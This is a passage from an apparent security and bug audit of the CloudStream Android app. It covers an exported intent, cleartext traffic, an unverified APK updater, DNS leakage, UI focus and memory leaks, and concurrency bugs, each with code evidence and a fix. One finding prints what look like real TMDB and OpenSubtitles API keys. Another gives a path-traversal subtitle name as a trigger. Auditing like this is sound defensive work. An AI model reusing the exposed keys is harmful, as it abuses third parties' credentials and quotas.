- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // OfflinePlaybackHelper.kt:41-57
  val links = intent.getStringArrayExtra(CloudStreamPackage.LINKS_EXTRA)
      ?.mapNotNull { tryParseJson<CloudStreamPackage.MinimalVideoLink>(it) } ?: emptyList()
  val id = intent.getIntExtra(CloudStreamPackage.ID_EXTRA, -1)
  val pos = intent.getLongExtra(CloudStreamPackage.POSITION_EXTRA, -1L)
  val dur = intent.getLongExtra(CloudStreamPackage.DURATION_EXTRA, -1L)
  if (id != -1 && pos != -1L) {
      val duration = if (dur != -1L) dur else DataStoreHelper.getViewPos(id)?.duration ?: pos
      DataStoreHelper.setViewPos(id, pos, duration)
  }
  ```
- **Reproduction / Trigger**: Any installed application launches `DownloadedPlayerActivity` with crafted extras.
- **Impact Analysis**: Unauthorized manipulation of user watch history, potential forced video playback, and open-redirect to attacker-selected media links.
- **Recommended Fix**:
  Validate intent origins or set `android:exported="false"` unless explicitly intended for external launch, and disallow external intents from mutating internal watch history.
- **Verification Command / Method**:
  Verify intent validation in `OfflinePlaybackHelper.kt:41-57`.

---

#### - [ ] [ISSUE-SEC-09] Hardcoded Production API Keys in Source Code for TMDB & OpenSubtitles
- **Exact File Path & Line Number(s)**:
  - `library/src/commonMain/kotlin/com/lagradost/cloudstream3/metaproviders/TmdbProvider.kt:67`
  - `app/src/main/java/com/lagradost/cloudstream3/ui/search/SearchSuggestionApi.kt:16`
  - `app/src/main/java/com/lagradost/cloudstream3/syncproviders/providers/OpenSubtitlesApi.kt:40`
- **Domain / Category**: Security, Network & Client Robustness
- **Severity & Priority**: **Medium**
- **Description**: Production API keys for TMDB and OpenSubtitles are checked into the Git repository as plaintext string constants.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // TmdbProvider.kt:67 & SearchSuggestionApi.kt:16
  private val tmdbApiKey = "e6333b32409e02a4a6eba6fb7ff866bb"
  private const val TMDB_API_KEY = "e6333b32409e02a4a6eba6fb7ff866bb"

  // OpenSubtitlesApi.kt:40
  const val API_KEY = "uyBLgFD17MgrYmA0gSXoKllMJBelOYj2"
  ```
- **Reproduction / Trigger**: Run grep or decompile compiled APKs to extract API keys.
- **Impact Analysis**: API key quota theft, unauthorized usage, and potential account suspension by TMDB or OpenSubtitles.
- **Recommended Fix**:
  Move API keys to Gradle build configuration fields (`BuildConfig.TMDB_API_KEY`) populated from environment variables, and rotate exposed keys.
- **Verification Command / Method**:
  Confirm string literals are removed from `TmdbProvider.kt:67` and `OpenSubtitlesApi.kt:40`.

---

#### - [ ] [ISSUE-SEC-10] Global Cleartext HTTP Traffic Enabled Without Network Security Configuration
- **Exact File Path & Line Number(s)**: `app/src/main/AndroidManifest.xml:91`
- **Domain / Category**: Security, Network & Client Robustness
- **Severity & Priority**: **Medium**
- **Description**: `AndroidManifest.xml` specifies `android:usesCleartextTraffic="true"` globally without a `network_security_config.xml` to restrict plain HTTP to specific trusted domains.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```xml
  <!-- AndroidManifest.xml:91 -->
  android:usesCleartextTraffic="true"
  ```
- **Reproduction / Trigger**: Connect to network and observe unencrypted HTTP traffic.
- **Impact Analysis**: Eavesdropping and traffic manipulation for all general app communications on insecure networks.
- **Recommended Fix**:
  Create `res/xml/network_security_config.xml` setting `cleartextTrafficPermitted="false"` by default, whitelisting only legacy extractor domains that strictly require HTTP.
- **Verification Command / Method**:
  Inspect `AndroidManifest.xml:91` and verify presence of `network_security_config`.

---

#### - [ ] [ISSUE-SEC-11] In-App Updater Installs Unverified APKs Without Signature or Checksum Verification
- **Exact File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/utils/InAppUpdater.kt:201-208, 217-229`
- **Domain / Category**: Security, Network & Client Robustness
- **Severity & Priority**: **Medium**
- **Description**: When `InAppUpdater` downloads an update APK from GitHub releases, it immediately launches the package installer via `openApk(...)` without checking the SHA-256 hash or validating that the signing certificate matches the currently running APK.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // InAppUpdater.kt:204-208
  updateLock.withLock {
      sink.writeAll(app.get(url).body.source())
      sink.close()
      openApk(this, Uri.fromFile(downloadedFile))
  }
  ```
- **Reproduction / Trigger**: Trigger an app update.
- **Impact Analysis**: If GitHub release assets or the download connection are compromised, the user can be prompted to install a rogue APK.
- **Recommended Fix**:
  Inspect downloaded APK signatures with `PackageManager.getPackageArchiveInfo(...)` and verify certificate fingerprints match the running application before invoking the package installer.
- **Verification Command / Method**:
  Inspect `InAppUpdater.kt:204-208` to verify signature validation.

---

#### - [ ] [ISSUE-SEC-12] Unsanitized Subtitle Track Filename Concatenation in Downloader
- **Exact File Path & Line Number(s)**:
  - `app/src/main/java/com/lagradost/cloudstream3/utils/downloader/DownloadUtils.kt:106-107`
  - `app/src/main/java/com/lagradost/cloudstream3/utils/downloader/DownloadManager.kt:1029, 1489-1491`
- **Domain / Category**: Security, Network & Client Robustness
- **Severity & Priority**: **Medium**
- **Description**: While `fileName` is sanitized, `link.name` (provided by third-party subtitle providers) is concatenated directly into `"$fileName ${link.name}"`. In `DownloadManager.kt:1490`, `subDir.createFileOrThrow(displayName)` is called with this unsanitized string.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // DownloadUtils.kt:106
  VideoDownloadManager.downloadThing(
      context ?: return@ioSafe,
      link,
      "$fileName ${link.name}", // link.name is NOT sanitized!
      folder,
      ...
  )
  ```
- **Reproduction / Trigger**: A remote subtitle provider returns a track name containing path traversal sequences (e.g. `../../subtitle.srt`).
- **Impact Analysis**: Subtitle files can be written outside designated download directories.
- **Recommended Fix**:
  Sanitize the full combined string via `sanitizeFilename("$fileName ${link.name}")` before passing to `downloadThing`.
- **Verification Command / Method**:
  Verify sanitization call in `DownloadUtils.kt:106`.

---

#### - [ ] [ISSUE-SEC-13] OkHttp Thread Starvation & UI Deadlock in Cloudflare & DDoS-Guard `runBlocking` Interceptors
- **Exact File Path & Line Number(s)**:
  - `app/src/main/java/com/lagradost/cloudstream3/network/CloudflareKiller.kt:55-78`
  - `app/src/main/java/com/lagradost/cloudstream3/network/DdosGuardKiller.kt:24-32`
- **Domain / Category**: Security, Network & Client Robustness
- **Severity & Priority**: **Medium**
- **Description**: OkHttp executes network interceptors synchronously. Wrapping long-running WebView challenge solvers (which can take up to 60 seconds with `delay(100L)`) in `runBlocking` inside `intercept` blocks OkHttp dispatcher threads and can deadlock if called from or awaited on the UI thread.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // CloudflareKiller.kt:55
  override fun intercept(chain: Interceptor.Chain): Response = runBlocking {
  // DdosGuardKiller.kt:24
  override fun intercept(chain: Interceptor.Chain): Response = runBlocking {
  ```
- **Reproduction / Trigger**: Trigger concurrent requests to sites protected by Cloudflare/DDoS-Guard challenges.
- **Impact Analysis**: Saturated OkHttp dispatcher thread pool, application freezing, and ANR crashes.
- **Recommended Fix**:
  Solve challenges asynchronously prior to network requests, or execute challenge resolvers on a dedicated background thread pool.
- **Verification Command / Method**:
  Inspect `CloudflareKiller.kt:55` and `DdosGuardKiller.kt:24`.

---

#### - [ ] [ISSUE-SEC-14] Plaintext DNS Query Leakage to Local ISP in Default "Smart Auto-DNS" Mode
- **Exact File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/network/DohProviders.kt:46-63, 81-91`
- **Domain / Category**: Security, Network & Client Robustness
- **Severity & Priority**: **Medium**
- **Description**: In `AutoFallbackDns`, `Dns.SYSTEM.lookup` is executed first. Because `addSmartAutoDns()` is CloudStream's default fallback in `RequestsHelper.kt:87`, all DNS queries are transmitted unencrypted over UDP port 53 to the local ISP's DNS servers. DoH is only queried if the local ISP returns a resolution failure.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // DohProviders.kt:50-52
  val addresses = Dns.SYSTEM.lookup(hostname)
  if (addresses.isNotEmpty()) addresses else dohDns.lookup(hostname)
  ```
- **Reproduction / Trigger**: Perform streaming searches and playback with default network settings.
- **Impact Analysis**: Complete leakage of domain browsing history to local network operators and ISPs; DNS hijacking if ISPs return redirect IPs instead of throwing `UnknownHostException`.
- **Recommended Fix**:
  Invert priority: query DoH first, falling back to system DNS only if DoH fails.
- **Verification Command / Method**:
  Inspect `DohProviders.kt:50` to confirm DoH resolution precedes system lookup.

---

#### - [ ] [ISSUE-NAV-04] Android TV D-Pad Focus Trap in Search Fragment on Empty Search History
- **File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/ui/search/SearchFragment.kt:194, 513`
- **Domain / Category**: UI Components, TV Navigation & Leaks (TV Focus / Navigation)
- **Severity & Priority**: **Medium**
- **Description**: In `SearchFragment.kt`, `binding.searchFilterType.nextFocusDownId` is set to `R.id.search_history_recycler`. When the user enters the search fragment with empty history or after clearing search history, `search_history_recycler` contains 0 items and has `descendantFocusability = FOCUS_AFTER_DESCENDANTS`. When the user is focused on `searchFilterType` and presses `DPAD_DOWN`, `CommonActivity.getNextFocus()` checks `target.isNotEmpty()`, which returns `false` and yields `null`. Focus cannot proceed down to the search exit target or content list, trapping focus.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // SearchFragment.kt:194
  binding.searchFilterType.nextFocusDownId = R.id.search_history_recycler
  ```
- **Reproduction / Trigger**: Open Search on Android TV with empty search history. Focus the filter chips and press `DPAD_DOWN`. Focus gets trapped.
- **Impact Analysis**: D-Pad navigation lockup on search screen when history is empty.
- **Recommended Fix**:
  Check `historyAdapter.itemCount > 0` before setting `nextFocusDownId = R.id.search_history_recycler`. If empty, point to `R.id.search_autofit_results`.
- **Verification Command / Method**:
  Verify downward focus moves to results or exit target when search history is empty.

---

#### - [ ] [ISSUE-NAV-05] LinearListLayout Off-Screen Scroll Loses Focus to Random Layout Elements on Android TV
- **File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/ui/result/LinearListLayout.kt:191-194`
- **Domain / Category**: UI Components, TV Navigation & Leaks (TV Focus / Navigation)
- **Severity & Priority**: **Medium**
- **Description**: In `LinearListLayout.onInterceptFocusSearch()`, when navigating past currently attached views in the episode list, `getViewFromPos(lookFor)` returns `null`. The layout manager triggers `scrollToPosition(lookFor)` asynchronously and immediately returns `null`. Returning `null` causes the parent RecyclerView/Activity to fall back to default focus search *before* the child view is scrolled into view and laid out. Focus jumps completely out of the episode list into the top player buttons or recommendation cards.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // LinearListLayout.kt:190-195
  val target = getViewFromPos(lookFor) ?: run {
      scrollToPosition(lookFor)
      return null
  }
  ```
- **Reproduction / Trigger**: Scroll down through a 50-episode list on Android TV using D-Pad down. As the list scrolls to unattached off-screen views, focus jumps out of the list to top header elements.
- **Impact Analysis**: Disorienting focus loss during episode list navigation on Android TV.
- **Recommended Fix**:
  Postpone focus search or smooth scroll with an attached `OnScrollListener` or focus listener, keeping focus pinned until the new item view is attached and focused.
- **Verification Command / Method**:
  Verify `LinearListLayout.kt` does not drop focus out of RecyclerView when scrolling to off-screen items.

---

#### - [ ] [ISSUE-NAV-06] LinearRecycleViewLayoutManager Fails Focus Interception on Nested Child Views
- **File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/widget/LinearRecycleViewLayoutManager.kt:14-24`
- **Domain / Category**: UI Components, TV Navigation & Leaks (TV Focus / Navigation)
- **Severity & Priority**: **Medium**
- **Description**: `RecyclerView.LayoutManager.getPosition(View)` expects an immediate child view of the RecyclerView. When the focused view is a nested child inside the item view (e.g., a button, image view, or checkbox inside the item row), `getPosition(focused)` returns `RecyclerView.NO_POSITION` (`-1`). Consequently, `position == count - 1` and `position == 0` evaluate to `false`, and the custom edge redirection to `nextFocusDown` or `nextFocusUp` never triggers.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // LinearRecycleViewLayoutManager.kt:13-24
  override fun onInterceptFocusSearch(focused: View, direction: Int): View? {
      return try {
          val position = getPosition(focused)
          val count = itemCount
          (if (position == count - 1 && direction == View.FOCUS_DOWN) {
              focused.rootView.findViewById(nextFocusDown)
          } else if (position == 0 && direction == View.FOCUS_UP) {
              focused.rootView.findViewById(nextFocusUp)
          } else {
              super.onInterceptFocusSearch(focused, direction)
          }) ?: super.onInterceptFocusSearch(focused, direction)
  ```
- **Reproduction / Trigger**: Focus an inner button within a list item at position 0 on Android TV. Press `DPAD_UP`. Edge focus interception fails because `getPosition(focused)` returns -1.
- **Impact Analysis**: Edge D-Pad navigation redirection fails when nested child views are focused.
- **Recommended Fix**:
  Use `findContainingItemView(focused)?.let { getPosition(it) }` instead of `getPosition(focused)`.
- **Verification Command / Method**:
  Verify `LinearRecycleViewLayoutManager.kt` uses `findContainingItemView(focused)`.

---

#### - [ ] [ISSUE-MEM-04] Compounding Observer Leak in AccountSelectActivity on ViewModel Data Updates
- **File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/ui/account/AccountSelectActivity.kt:135-187`
- **Domain / Category**: UI Components, TV Navigation & Leaks (Memory Leak / UI Logic)
- **Severity & Priority**: **Medium**
- **Description**: In `AccountSelectActivity.kt`, LiveData observers for `selectedKeyIndex` and `isEditing` are declared inside the observer for `accountViewModel.accounts`. Every time `accountViewModel.accounts` emits a new list, a new `AccountAdapter` is created, and new duplicate observers are attached to `selectedKeyIndex` and `isEditing`. These nested observers accumulate across the Activity's lifecycle, resulting in multiple concurrent dispatches to `adapter.notifyDataSetChanged()`.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // AccountSelectActivity.kt:135-187
  observe(accountViewModel.accounts) { liveAccounts ->
      val adapter = AccountAdapter(...)
      recyclerView.adapter = adapter
      ...
      observe(accountViewModel.selectedKeyIndex) { selectedKeyIndex -> ... }
      observe(accountViewModel.isEditing) { isEditing -> ... }
      binding.editAccountButton.setOnClickListener { ... }
  }
  ```
- **Reproduction / Trigger**: Add or switch accounts multiple times in `AccountSelectActivity`. Observe exponential growth in observer notifications and redundant adapter data binds.
- **Impact Analysis**: Memory churn, multiple duplicate observer invocations, and redundant UI redraws.
- **Recommended Fix**:
  Move observers for `selectedKeyIndex` and `isEditing` outside the `accounts` observer into `onCreate()`. Initialize `AccountAdapter` once and use `submitList()`.
- **Verification Command / Method**:
  Inspect `AccountSelectActivity.kt` to ensure observers are registered at top-level `onCreate()`.

---

#### - [ ] [ISSUE-MEM-05] Accumulating LiveData Observers in MainActivity Page Observation
- **File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/MainActivity.kt:1637-1640`
- **Domain / Category**: UI Components, TV Navigation & Leaks (Memory Leak)
- **Severity & Priority**: **Medium**
- **Description**: In `MainActivity.kt`, inside the `page` observer, every page transition attaches an additional observer to `viewModel.favoriteStatus` on the `MainActivity` lifecycle owner. As the user navigates between pages, dozens of duplicate observers accumulate, firing redundantly on every favorite status change.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // MainActivity.kt:1637-1640
  observeNullable(viewModel.page) { ...
      observeNullable(viewModel.favoriteStatus) { ... }
  }
  ```
- **Reproduction / Trigger**: Navigate across bottom navigation tabs 10 times. Update favorite status of any item. Observe the callback executing 10 times in parallel.
- **Impact Analysis**: Compounding observer registrations, redundant Main thread processing, and memory leaks.
- **Recommended Fix**:
  Move `observeNullable(viewModel.favoriteStatus)` to `onCreate()` or unregister the previous observer prior to attaching a new one.
- **Verification Command / Method**:
  Verify `observeNullable(viewModel.favoriteStatus)` is not nested inside another observer.

---

#### - [ ] [ISSUE-UI-02] Global `ioSafe` Launches Non-Lifecycle CoroutineScopes in ViewModels, Surviving `onCleared`
- **File Path & Line Number(s)**:
  - `app/src/main/java/com/lagradost/cloudstream3/utils/Coroutines.kt:27`
  - `app/src/main/java/com/lagradost/cloudstream3/ui/result/ResultViewModel2.kt:700-750`
- **Domain / Category**: UI Components, TV Navigation & Leaks (Concurrency / Coroutine Scope Leak)
- **Severity & Priority**: **Medium**
- **Description**: `ioSafe` constructs an unmanaged `CoroutineScope` with a standalone `SupervisorJob()`. When ViewModels call `ioSafe { ... }` instead of `viewModelScope.launchSafe { ... }`, the launched coroutines are completely detached from the ViewModel lifecycle. If the user navigates away or closes the screen, requests launched via `ioSafe` continue executing indefinitely, wasting battery and network bandwidth and attempting to mutate defunct states.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // Coroutines.kt:27
  fun ioSafe(work: suspend (() -> Unit)) =
      CoroutineScope(workerDispatcher + SupervisorJob()).launchSafe { work() }
  ```
- **Reproduction / Trigger**: Open detail screen for a show with multiple providers. Immediately navigate back. Coroutines launched via `ioSafe` continue resolving and fetching data in the background.
- **Impact Analysis**: Leaked coroutine execution, background data consumption, and orphaned state modifications.
- **Recommended Fix**:
  Deprecate `ioSafe` inside ViewModels. Use `viewModelScope.launch(Dispatchers.IO)` so cancellation cascades properly upon `onCleared()`.
- **Verification Command / Method**:
  Verify ViewModels utilize `viewModelScope` rather than standalone `ioSafe` helper.

---

#### - [ ] [ISSUE-UI-03] IndexOutOfBoundsException in DownloadFragment Stream Dialog Clipboard Access
- **File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/ui/download/DownloadFragment.kt:332-334`
- **Domain / Category**: UI Components, TV Navigation & Leaks (Unhandled Exception / NPE)
- **Severity & Priority**: **Medium**
- **Description**: In `DownloadFragment.kt`, when opening the Stream URL dialog, the clipboard manager is queried for the primary clip. If the clipboard service returns a `primaryClip` that has zero items (`itemCount == 0`), calling `getItemAt(0)` throws an unhandled `java.lang.IndexOutOfBoundsException: Index: 0, Size: 0`, crashing the app when opening the stream dialog.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // DownloadFragment.kt:332-334
  (activity?.getSystemService(Context.CLIPBOARD_SERVICE) as? ClipboardManager)?.primaryClip?.getItemAt(
      0
  )?.text?.toString()?.let { copy -> ... }
  ```
- **Reproduction / Trigger**: Clear device clipboard or have an empty clip. Click "Play from URL" in Downloads fragment. The app crashes with `IndexOutOfBoundsException`.
- **Impact Analysis**: Immediate crash when opening stream dialog with empty clipboard.
- **Recommended Fix**:
  Guard with `primaryClip?.takeIf { it.itemCount > 0 }?.getItemAt(0)`.
- **Verification Command / Method**:
  Inspect `DownloadFragment.kt:332` to confirm clipboard item count validation.

---

#### - [ ] [ISSUE-UI-05] Direct Unmanaged ViewModel Instantiation Inside View Adapter
- **File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/ui/home/HomeParentItemAdapterPreview.kt:461`
- **Domain / Category**: UI Components, TV Navigation & Leaks (Architecture / ViewModel)
- **Severity & Priority**: **Medium**
- **Description**: In `HomeParentItemAdapterPreview.kt`, clicking on a watch status button directly instantiates `ResultViewModel2()` via its parameterless constructor instead of retrieving the scoped ViewModel via `ViewModelProvider`. This unmanaged instance is discarded immediately after launching coroutines, bypassing ViewModelStore caching, configuration change retention, and lifecycle tracking.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // HomeParentItemAdapterPreview.kt:461
  ResultViewModel2().updateWatchStatus(...)
  ```
- **Reproduction / Trigger**: Tap watch status bookmark button on home preview card. An unmanaged ViewModel is created and discarded.
- **Impact Analysis**: Architectural anti-pattern, wasted allocations, and detached coroutine execution.
- **Recommended Fix**:
  Pass a callback lambda from `HomeFragment` to the adapter, or pass the scoped ViewModel instance down from `HomeFragment`.
- **Verification Command / Method**:
  Verify `HomeParentItemAdapterPreview.kt` does not directly call `ResultViewModel2()`.

---

#### - [ ] [ISSUE-PLY-05] Background Thread UI View Mutations in `BaseFetchButton` & `GeneratorPlayer`
- **File Path & Line Number(s)**:
  - `app/src/main/java/com/lagradost/cloudstream3/ui/download/button/BaseFetchButton.kt:159-171`
  - `app/src/main/java/com/lagradost/cloudstream3/ui/player/GeneratorPlayer.kt:896, 914, 917`
- **Domain / Category**: Media Playback, ExoPlayer & Audio Focus (UI / Threading)
- **Severity & Priority**: **Medium**
- **Description**: In `BaseFetchButton.kt`, `downloadDeleteEvent` and `downloadStatusEvent` are invoked directly from background download workers (such as `VideoDownloadManager` running on `Dispatchers.IO`). The callbacks invoke `resetView()` and `setStatus(status)`, which directly access and mutate Android views (`progressBar.progress = 0`, `button.setImageDrawable(...)`) on the background thread. Similarly, in `GeneratorPlayer.kt:896`, `binding.applyBtt.hideProgress()` and `dialog.dismissSafe(activity)` are invoked inside `ioSafe { ... }`. Touching views from outside the UI thread throws `CalledFromWrongThreadException`.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // BaseFetchButton.kt:159-171
  fun downloadStatusEvent(data: Pair<Int, VideoDownloadManager.DownloadType>) {
      val (id, status) = data
      if (id == persistentId) {
          currentMetaData.status = status
          setStatus(status)
      }
  }

  fun downloadDeleteEvent(data: Int) {
      if (data == persistentId) {
          resetView()
      }
  }

  // GeneratorPlayer.kt:894-918
  ioSafe {
      ...
      binding.applyBtt.hideProgress() // Line 896
      dialog.dismissSafe(activity) // Line 917
  }
  ```
- **Reproduction / Trigger**: Start download; trigger progress update from worker thread. The app throws `android.view.ViewRootImpl$CalledFromWrongThreadException: Only the original thread that created a view hierarchy can touch its views.`
- **Impact Analysis**: Intermittent UI crashes during download progress and player dialog updates.
- **Recommended Fix**:
  Post UI mutations to the main thread:
  ```kotlin
  downloadStatusEvent += { (id, status) ->
      if (id == currentId) {
          post { setStatus(status) }
      }
  }
  ```
  In `GeneratorPlayer.kt`:
  ```kotlin
  activity?.runOnUiThread {
      binding.applyBtt.hideProgress()
      dialog.dismissSafe(activity)
  }
  ```
- **Verification Command / Method**:
  Verify view modifications in `BaseFetchButton` and `GeneratorPlayer` are dispatched to Main thread.

---

#### - [ ] [ISSUE-COR-26] Broken Locking in `AuthRepo.authData()` Reading `cachedAccounts` Under Wrong Lock
- **File Path & Line Number(s)**:
  - `app/src/main/java/com/lagradost/cloudstream3/syncproviders/AuthRepo.kt:101-105`
  - `app/src/main/java/com/lagradost/cloudstream3/syncproviders/AccountManager.kt:51, 77-98`
- **Domain / Category**: Core Services, Persistence & Concurrency (Concurrency / Core)
- **Severity & Priority**: **Medium**
- **Description**: `AuthRepo.authData()` acquires a synchronization lock on `AccountManager.cachedAccountIds`. However, inside the synchronized block, it reads `AccountManager.cachedAccounts[idPrefix]`. In `AccountManager`, all write mutations to `cachedAccounts` synchronize on `cachedAccounts`, NOT `cachedAccountIds`. Because the reader lock differs from the writer lock, there is zero mutual exclusion between reading and writing `cachedAccounts`. If `updateAccounts` modifies or rehashes the `HashMap` while `authData` is executing, it results in dirty reads or throws `ConcurrentModificationException`.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // AuthRepo.kt:101-105
  fun authData(idPrefix: String): AuthData? {
      synchronized(AccountManager.cachedAccountIds) {
          return AccountManager.cachedAccounts[idPrefix]?.firstOrNull()
      }
  }

  // AccountManager.kt:51, 77-98
  fun updateAccounts(idPrefix: String) {
      synchronized(cachedAccounts) {
          ...
          cachedAccounts[idPrefix] = ...
      }
  }
  ```
- **Reproduction / Trigger**: Concurrently invoke account synchronization while authenticating or fetching credentials. Dirty reads or `ConcurrentModificationException` occurs.
- **Impact Analysis**: Race conditions and concurrency exceptions during account authentication.
- **Recommended Fix**:
  Synchronize on `AccountManager.cachedAccounts` in `AuthRepo.authData()`:
  ```kotlin
  fun authData(idPrefix: String): AuthData? {
      synchronized(AccountManager.cachedAccounts) {
          return AccountManager.cachedAccounts[idPrefix]?.firstOrNull()
      }
  }
  ```
- **Verification Command / Method**:
  Verify `AuthRepo.kt:102` synchronizes on `AccountManager.cachedAccounts`.

---

#### - [ ] [ISSUE-COR-27] `SyncRepo` Swallows `CancellationException` in `runCatching`
- **File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/syncproviders/SyncRepo.kt:12-30`
- **Domain / Category**: Core Services, Persistence & Concurrency (Coroutines / Cancellation)
- **Severity & Priority**: **Medium**
- **Description**: Kotlin's `runCatching { ... }` catches `Throwable`, which includes `java.util.concurrent.CancellationException`. When a ViewModel's coroutine scope is cancelled (e.g. user navigates away from the screen while a sync call is in flight), the underlying network job is cancelled via `CancellationException`. Because `runCatching` catches `CancellationException` and converts it into `Result.failure(cancellationException)`, the cancellation does not propagate up the coroutine job hierarchy. The caller ViewModel treats it as an API failure rather than a cancellation, leading to inappropriate error toasts, retry attempts, or memory retention.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // SyncRepo.kt:12-30
  suspend fun updateStatus(idPrefix: String, syncId: String, status: AbstractSyncProvider.SyncStatus): Result<Boolean> =
      runCatching {
          val repo = getRepo(idPrefix) ?: return@runCatching false
          repo.updateStatus(syncId, status)
      }
  ```
- **Reproduction / Trigger**: Trigger sync update and immediately exit screen. The ViewModel receives a failure result rather than cancellation and executes error handling logic.
- **Impact Analysis**: Violates structured concurrency; false error reporting on normal navigation.
- **Recommended Fix**:
  Rethrow `CancellationException` or use a cancellation-safe `runCatchingCancellable` wrapper:
  ```kotlin
  inline fun <T> runCatchingCancellable(block: () -> T): Result<T> {
      return try {
          Result.success(block())
      } catch (e: CancellationException) {
          throw e
      } catch (e: Throwable) {
          Result.failure(e)
      }
  }
  ```
- **Verification Command / Method**:
  Verify `SyncRepo.kt` does not swallow `CancellationException`.

---

#### - [ ] [ISSUE-COR-28] Silent Backup Failure Absorption via `PrintWriter`
- **File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/utils/BackupUtils.kt:233-235`
- **Domain / Category**: Core Services, Persistence & Concurrency (Data Loss / Reliability)
- **Severity & Priority**: **Medium**
- **Description**: By Java specification (`java.io.PrintWriter`), `PrintWriter` methods (including `print()`, `println()`, `write()`) **suppress all `IOException`s**. If writing fails (e.g. device storage full, write permission revoked, remote document provider disconnected, or truncated socket/pipe), `PrintWriter` does NOT throw an exception; it merely sets an internal boolean flag accessible via `checkError()`. Because `checkError()` is never called in `BackupUtils.kt`, when backup writes fail, `use { ... }` finishes without error, and `CommonActivity.showToast(activity, R.string.backup_success)` is displayed to the user, falsely assuring them that their backup succeeded.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // BackupUtils.kt:231-235
  context.contentResolver.openOutputStream(uri)?.use { fileStream ->
      PrintWriter(fileStream).print(backupFile.toJson())
  }
  CommonActivity.showToast(activity, R.string.backup_success, Toast.LENGTH_SHORT)
  ```
- **Reproduction / Trigger**: Attempt backup to a full storage partition or read-only destination. The app displays "Backup Success" while creating an empty 0-byte file.
- **Impact Analysis**: Irreversible data loss and false assurance of data safety.
- **Recommended Fix**:
  Use `BufferedWriter` / `OutputStreamWriter` directly:
  ```kotlin
  context.contentResolver.openOutputStream(uri)?.use { fileStream ->
      fileStream.bufferedWriter().use { writer ->
          writer.write(backupFile.toJson())
          writer.flush()
      }
  } ?: throw IOException("Failed to open output stream for backup URI")
  ```
- **Verification Command / Method**:
  Verify `BackupUtils.kt:233` uses `bufferedWriter()` instead of `PrintWriter`.

---

#### - [ ] [ISSUE-COR-29] `ApkInstaller` Leaks `PackageInstallerService` Via Static Inner Class Reference
- **File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/utils/PackageInstaller.kt:23-47`
- **Domain / Category**: Core Services, Persistence & Concurrency (Memory Leak)
- **Severity & Priority**: **Medium**
- **Description**: `delayedInstaller` is a property stored on `companion object ApkInstaller`, which is a static JVM object. `DelayedInstaller` is declared as an `inner class` (not a `nested class`). In Kotlin/Java, an `inner class` holds an implicit, strong reference to its enclosing outer class instance (`ApkInstaller.this`). The outer `ApkInstaller` holds a strong reference to `val service: PackageInstallerService` (which is an active Android `Service` and `Context`). When an update installation is delayed/postponed, `delayedInstaller` is populated with a `DelayedInstaller` instance, permanently preventing `PackageInstallerService` from being garbage collected.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // PackageInstaller.kt:23, 47
  class ApkInstaller(val service: PackageInstallerService) {
      ...
      companion object {
          private var delayedInstaller: DelayedInstaller? = null
      }

      inner class DelayedInstaller(val uri: Uri) { ... }
  }
  ```
- **Reproduction / Trigger**: Trigger an app update that defers installation. Inspect heap for `PackageInstallerService`. It is retained by `ApkInstaller$Companion.delayedInstaller -> ApkInstaller.this -> service`.
- **Impact Analysis**: Memory leak of Android `Service` context and associated resources.
- **Recommended Fix**:
  Make `DelayedInstaller` a top-level or `nested class` (without the `inner` modifier):
  ```kotlin
  class DelayedInstaller(val uri: Uri) { ... }
  ```
- **Verification Command / Method**:
  Inspect `PackageInstaller.kt:47` to ensure `DelayedInstaller` is not an `inner` class.

---

#### - [ ] [ISSUE-COR-30] `ConsistentLiveData` Race Conditions Between `postValue` and `setValue`
- **File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/utils/ConsistentLiveData.kt:15-35`
- **Domain / Category**: Core Services, Persistence & Concurrency (Concurrency / LiveData)
- **Severity & Priority**: **Medium**
- **Description**: `ConsistentLiveData` attempts to provide immediate synchronous reads for `postValue` by tracking `internalValue`. However, `postValue` delegates to Android's `super.postValue(value)` (which schedules a Runnable on the Main thread handler) and then writes `internalValue = value`. Because `internalValue` is not `volatile` and access is not synchronized, if Thread A calls `postValue(V1)` and immediately after Thread B calls `postValue(V2)` or Thread C calls `setValue(V3)` on the Main thread, writes to `internalValue` can be reordered or overwritten in CPU cache. Observers receive values in one order while `getValue()` reads a conflicting state.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // ConsistentLiveData.kt:15-35
  class ConsistentLiveData<T>(private val defaultValue: T) : MutableLiveData<T>(defaultValue) {
      private var internalValue: T = defaultValue

      override fun postValue(value: T) {
          super.postValue(value)
          internalValue = value
      }

      override fun setValue(value: T) {
